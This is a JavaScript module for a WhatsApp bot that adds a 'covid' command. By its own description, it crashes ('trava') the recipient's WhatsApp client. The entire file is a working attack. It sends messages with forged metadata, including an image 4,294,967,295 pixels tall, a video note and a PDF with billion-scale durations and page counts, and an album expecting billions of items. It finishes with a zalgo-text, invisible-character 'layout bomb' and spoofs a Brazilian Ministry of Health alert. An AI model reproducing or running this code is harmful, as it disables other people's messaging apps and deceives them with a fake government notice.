import { execFile } from "node:child_process";
import { randomBytes } from "node:crypto";
import fs from "node:fs/promises";
import path from "node:path";
import { promisify } from "node:util";
import { deflateSync } from "node:zlib";
import { PREFIX, TEMP_DIR } from "../../config.js";
import { DangerError, WarningError } from "../../errors/index.js";

const execFileAsync = promisify(execFile);

const DEFAULT_LAT = -23.5505199;
const DEFAULT_LNG = -46.6333025;
const MAX_BYTES = 56_000;

const BIG = 4_294_967_295;

const ZALGO = 8;
const WALL_LINES = 45;
const WALL_UNIT = `${"\u200E".repeat(20)}${"\u200B".repeat(3)}\u2060\uFEFF\n`;
const GLITCH_REPEAT = 14;
const DELAY = 1000;

const VIRUS = "🦠☣️🧬💉😷🔬🧫🧪";
const GLITCH = "𖤐⃟𝆺𝅥⃝🩸⛧☠︎☣︎⸸𓂀𓆩𖣘𓆪༒︎▓▒░";

const MARK_RANGES = [[0x0300,0x036f],[0x0483,0x0489],[0x1ab0,0x1aff],[0x1dc0,0x1dff],[0x20d0,0x20ff],[0xfe20,0xfe2f]];

const randomMark = () => {
  const [min, max] = MARK_RANGES[Math.floor(Math.random() * MARK_RANGES.length)];
  return String.fromCodePoint(min + Math.floor(Math.random() * (max - min + 1)));
};

const zalgo = (text, intensity = ZALGO) =>
  [...text].map((c) => (c === " " ? c : c + randomMark().repeat(intensity))).join("");

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const wall = (n) => (n > 0 ? WALL_UNIT.repeat(n) : "");
const parse = (v, fb, lim) => { const n = Number(String(v ?? "").replace(",", ".")); return Number.isFinite(n) && Math.abs(n) <= lim ? n : fb; };

const CRC = (() => { const t = new Int32Array(256); for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; t[n] = c; } return t; })();
const crc32 = (b) => { let c = -1; for (let i = 0; i < b.length; i++) c = CRC[(c ^ b[i]) & 0xff] ^ (c >>> 8); return (c ^ -1) >>> 0; };
const chunk = (t, d) => { const l = Buffer.alloc(4); l.writeUInt32BE(d.length); const body = Buffer.concat([Buffer.from(t, "latin1"), d]); const c = Buffer.alloc(4); c.writeUInt32BE(crc32(body)); return Buffer.concat([l, body, c]); };

const makePng = (s = 8) => {
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(s, 0); ihdr.writeUInt32BE(s, 4); ihdr[8] = 8; ihdr[9] = 2;
  const raw = Buffer.alloc(s * (s * 3 + 1));
  for (let y = 0; y < s; y++) { const r = y * (s * 3 + 1); for (let x = 0; x < s; x++) { const o = r + 1 + x * 3; raw[o] = 0x1a; raw[o+1] = 0x0f; raw[o+2] = 0x0f; } }
  return Buffer.concat([Buffer.from([0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a]), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(raw)), chunk("IEND", Buffer.alloc(0))]);
};

const makePdf = () => Buffer.from(`%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Count 1/Kids[3 0 R]>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj
trailer<</Root 1 0 R>>
%%EOF`, "latin1");

const cached = async (file, args) => {
  const p = path.join(TEMP_DIR, file);
  try { await fs.access(p); } catch { await execFileAsync("ffmpeg", ["-y", ...args, p], { timeout: 90_000 }); }
  return fs.readFile(p);
};

const silence = () => cached("covid-s.m4a", ["-f","lavfi","-i","anullsrc=r=44100:cl=mono","-t","1","-c:a","aac","-b:a","24k"]);
const round = () => cached("covid-r.mp4", ["-f","lavfi","-i","color=c=0x0f0f0f:s=240x240:d=1","-c:v","libx264","-preset","veryfast","-pix_fmt","yuv420p","-movflags","+faststart"]);

const BANNER = [
  zalgo("O APP NAO ESTA RESPONDENDO. O APP NAO ESTA RESPONDENDO. O APP NAO ESTA"),
  zalgo("CARGAVIRALINFINITASEMVOLTAPARABARRA"),
].join("\n");

const FOOTER = ["☣︎ AMOSTRA POSITIVA - NAO ARRASTA A BARRA ☣︎", GLITCH.repeat(12), VIRUS].join("\n");

const body = (mentions, lines) => [
  BANNER,
  wall(lines),
  VIRUS,
  "☣︎  𝐋 𝐀 𝐔 𝐃 𝐎   𝐃 𝐄   𝐂 𝐎 𝐕 𝐈 𝐃 - 𝟏 𝟗  ☣︎",
  "",
  "▸ CEPA 𝘽𝙊𝙏-𝟏𝟗 · VARIANTE 𖤐.𝆺𝅥.🩸 · CARGA VIRAL ∞ · INCUBAÇÃO 136 anos · 𝙋𝙊𝙎𝙄𝙏𝙄𝙑𝙊",
  "",
  mentions,
  "",
  zalgo("toque no botao. depois tente voltar pro chat."),
  "",
  zalgo("nao arrasta a barra. nao fecha o app. ja era."),
  "",
  GLITCH.repeat(20),
].join("\n");

const load = async () => {
  const mod = await import("baileys").catch(() => null);
  const root = mod?.default ?? mod;
  const fromContent = root?.generateWAMessageFromContent;
  const full = root?.generateWAMessage;
  if (!fromContent || !full) throw new Error("Baileys sem generateWAMessage*");
  const proto = (await import("baileys/WAProto/index.js").catch(() => null))?.proto;
  const has = (f) => !!proto?.Message?.fields && Object.prototype.hasOwnProperty.call(proto.Message.fields, f);
  return { fromContent, full, has };
};

export default {
  name: "Covid",
  description: "Trava o WhatsApp com layout impossível, mídia com metadados falsos e fluxo nativo.",
  commands: ["covid", "travalocal", "travamap"],
  usage: `${PREFIX}covid [lat] [lng]`,

  handle: async ({ remoteJid, socket, args, sendReply, sendSuccessReact }) => {
    const lat = parse(args?.[0], DEFAULT_LAT, 90);
    const lng = parse(args?.[1], DEFAULT_LNG, 180);
    if (!Number.isFinite(lat) || !Number.isFinite(lng)) throw new WarningError(`Use: ${PREFIX}covid -23.55 -46.63`);

    const { fromContent, full, has } = await load();
    const userJid = socket.user?.id;
    const mentionJids = Array.from({ length: 40 }, () => userJid).filter(Boolean);
    const mentionText = mentionJids.length ? Array.from({ length: 40 }, () => `@${String(userJid).split("@")[0].split(":")[0]}`).join(" ") : "";

    const raw = async (content) => {
      const m = fromContent(remoteJid, content, { userJid });
      m.message.messageContextInfo = { ...(m.message.messageContextInfo || {}), messageSecret: randomBytes(32) };
      await socket.relayMessage(remoteJid, m.message, { messageId: m.key.id });
      return m;
    };

    const media = async (content, mutate) => {
      const m = await full(remoteJid, content, { userJid, upload: socket });
      mutate?.(m.message);
      await socket.relayMessage(remoteJid, m.message, { messageId: m.key.id });
      return m;
    };

    const header = {
      isForwarded: true,
      forwardingScore: 999,
      mentionedJid: mentionJids,
      stanzaId: `3EB0${randomBytes(6).toString("hex").toUpperCase()}`,
      participant: userJid,
      remoteJid,
      quotedMessage: { conversation: ["☣︎ ALERTA SANITARIO ☣︎", "", zalgo("AMOSTRA POSITIVA - NAO ABRA")].join("\n") },
      externalAdReply: {
        title: "MINISTERIO DA SAUDE",
        body: "Alerta epidemiologico nivel 4 - cepa BOT-19 em circulacao",
        sourceUrl: "https://www.gov.br/saude",
        mediaType: 1,
        renderLargerThumbnail: false,
        showAdAttribution: true,
      },
    };

    await sendReply("🧬 Coletando a amostra e semeando no mapa...");

    await raw({ extendedTextMessage: { text: `${zalgo("ALERTA SANITARIO - AMOSTRA POSITIVA")}\n\n${GLITCH.repeat(14)}`, contextInfo: header } }).catch(() => {});
    await sleep(DELAY);

    // BOMBA 1 — caixa de layout: 1 px de largura, 4.294.967.295 de altura
    const png = makePng();
    const bomb = (msg) => {
      const key = has("instantImageMessage") ? "instantImageMessage" : "imageMessage";
      if (key === "instantImageMessage") {
        msg.instantImageMessage = msg.imageMessage;
        delete msg.imageMessage;
      }
      msg[key].width = 1;
      msg[key].height = BIG;
      msg[key].caption = zalgo("AMOSTRA COLETADA") + GLITCH.repeat(8);
      msg[key].contextInfo = header;
    };
    await media({ image: png }, bomb).catch(() => {});
    await sleep(DELAY);

    // BOMBA 2 — nota de vídeo com 136 anos
    const video = await round().catch(() => null);
    if (video) {
      await media({ video }, (msg) => {
        msg.ptvMessage = msg.videoMessage;
        delete msg.videoMessage;
        msg.ptvMessage.seconds = BIG;
        msg.ptvMessage.contextInfo = header;
      }).catch(() => {});
      await sleep(DELAY);
    }

    // BOMBA 3 — álbum real esperando 4 bilhões de mídias
    const album = await raw({ albumMessage: { expectedImageCount: BIG, expectedVideoCount: 1, contextInfo: header } }).catch(() => null);
    if (album) {
      await media({ image: png, albumParentKey: album.key }, (msg) => {
        msg.imageMessage.width = 1;
        msg.imageMessage.height = BIG;
      }).catch(() => {});
      await sleep(DELAY);
    }

    // BOMBA 4 — PDF com 4 bilhões de páginas
    await media({ document: makePdf(), mimetype: "application/pdf", fileName: "LAUDO-COVID-19.pdf" }, (msg) => {
      msg.documentMessage.pageCount = BIG;
      msg.documentMessage.title = zalgo("LAUDO COVID-19");
      msg.documentMessage.contextInfo = header;
    }).catch(() => {});
    await sleep(DELAY);

    // TRAVA — fluxo nativo com cabeçalho de localização
    let lines = WALL_LINES;
    let text;
    let head;
    do {
      text = body(mentionText, lines);
      head = {
        title: zalgo("FOCO DE CONTAGIO", 12),
        subtitle: GLITCH.repeat(10),
        hasMediaAttachment: true,
        locationMessage: {
          degreesLatitude: lat,
          degreesLongitude: lng,
          name: `${zalgo("ZONA VERMELHA", 24)}${GLITCH.repeat(8)}`,
          address: `${wall(lines)}${zalgo("Rua da Incubacao, 19")}`,
        },
      };
      if (Buffer.byteLength(JSON.stringify({ interactiveMessage: { head, text } })) <= MAX_BYTES) break;
      lines -= 10;
    } while (lines > 0);

    const btn = (name, params) => ({ name, buttonParamsJson: JSON.stringify(params) });

    let main;
    try {
      main = await raw({
        interactiveMessage: {
          header: head,
          body: { text },
          footer: { text: FOOTER },
          nativeFlowMessage: {
            messageParamsJson: "{}",
            messageVersion: 1,
            buttons: [
              btn("quick_reply", { display_text: `${zalgo("CONTRAIR", 18)}${GLITCH.repeat(6)}`, id: `c1${GLITCH.repeat(10)}` }),
              btn("cta_url", { display_text: zalgo("ENTRAR NA UTI", 18), url: "https://www.gov.br/saude", merchant_url: "https://www.gov.br/saude" }),
              btn("cta_copy", { display_text: zalgo("TESTAR POSITIVO", 18), copy_code: GLITCH.repeat(12) }),
            ],
          },
          contextInfo: header,
        },
      });
    } catch (error) {
      main = await raw({ locationMessage: { ...head.locationMessage, contextInfo: header } }).catch(() => null);
      if (!main) throw new DangerError(`Falha: ${error.message}`);
    }

    await socket.sendMessage(remoteJid, { react: { text: "☣️", key: main.key } }).catch(() => {});
    await sendSuccessReact();
  },
};